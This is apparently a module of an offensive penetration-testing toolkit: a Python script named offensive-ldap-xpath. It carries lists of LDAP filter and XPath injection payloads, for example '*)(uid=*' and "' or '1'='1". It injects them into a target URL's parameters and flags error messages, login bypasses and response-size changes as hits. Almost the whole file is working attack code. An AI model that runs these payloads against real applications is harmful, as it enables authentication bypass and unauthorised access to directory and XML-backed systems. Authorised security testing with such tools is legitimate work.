#!/usr/bin/env python3
"""offensive-ldap-xpath - injection into directory and XML query parsers.

Emits the payload set for LDAP filters and XPath expressions, then probes an
endpoint: error signatures, authentication bypass and boolean deltas.
"""
import argparse
import os
import sys
import urllib.parse

ROOT = os.path.abspath(os.path.join(os.path.dirname(__file__), *([".."] * 4)))
sys.path.insert(0, os.path.join(ROOT, "tools", "lib"))
from mred import log, net

LDAP = [
    "*", "*)(uid=*", "*)(|(uid=*", "admin*", "admin)(&(password=*))",
    "*)(objectClass=*", "\\2a", "*))%00", "*))(|(cn=*",
    "x)(cn=*))(|(cn=x",
]
XPATH = [
    "' or '1'='1", "' or 1=1 or ''='", "x' or name()='username' or 'x'='y",
    "' or count(/*)>0 or '", "1 or 1=1", "]|//*[", "' or substring('abc',1,1)='a",
]
ERRORS = ["ldap", "invalid dn", "filter", "protocol error", "xpath", "xml", "xpathexception",
          "msxml", "system.xml", "javax.xml", "syntax error", "malformed"]


def build(url, payload):
    if "FUZZ" in url:
        return url.replace("FUZZ", urllib.parse.quote(payload, safe=""))
    base, qs = url.split("?", 1)
    params = dict(urllib.parse.parse_qsl(qs))
    for k in params:
        params[k] = payload
    return base + "?" + urllib.parse.urlencode(params)


def run(a):
    log.banner("ldap/xpath injection")
    payloads = (LDAP if a.kind in ("ldap", "both") else []) + \
               (XPATH if a.kind in ("xpath", "both") else [])
    if not a.url:
        for p in payloads:
            log.raw(f"    {p}")
        return 0

    baseline = net.get(build(a.url, "1"), timeout=a.timeout)
    log.info(f"baseline {baseline.status} {baseline.length}b")
    hits = []
    for p in payloads:
        r = net.get(build(a.url, p), timeout=a.timeout)
        if not r.status:
            continue
        err = [e for e in ERRORS if e in r.text.lower()]
        auth = any(w in r.text.lower() for w in ("welcome", "dashboard", "logged in", "token"))
        delta = abs(r.length - baseline.length)
        if err:
            log.ok(f"ERROR  {p!r:<34} -> {err[:2]}")
            hits.append(("error", p, r.status, str(err[:2])))
        elif auth and not any(w in baseline.text.lower() for w in ("welcome", "token")):
            log.ok(f"BYPASS {p!r:<34} -> {r.length}b")
            hits.append(("bypass", p, r.status, r.length))
        elif delta > 40:
            log.info(f"delta  {p!r:<34} {r.length}b")
            hits.append(("delta", p, r.status, r.length))

    if not hits:
        log.warn("nol indikasi")
    if a.evidence and hits:
        log.save(a.evidence, "ldap-xpath.txt",
                 "\n".join("\t".join(map(str, h)) for h in hits))
    return 0


def add_args(p):
    p.add_argument("--url", default="", help="?user=FUZZ")
    p.add_argument("--kind", default="both", choices=["ldap", "xpath", "both"])
    p.add_argument("--timeout", type=float, default=12)
    p.add_argument("--evidence", default="")


if __name__ == "__main__":
    ap = argparse.ArgumentParser(prog="offensive_ldap_xpath", description=__doc__)
    add_args(ap)
    sys.exit(run(ap.parse_args()))
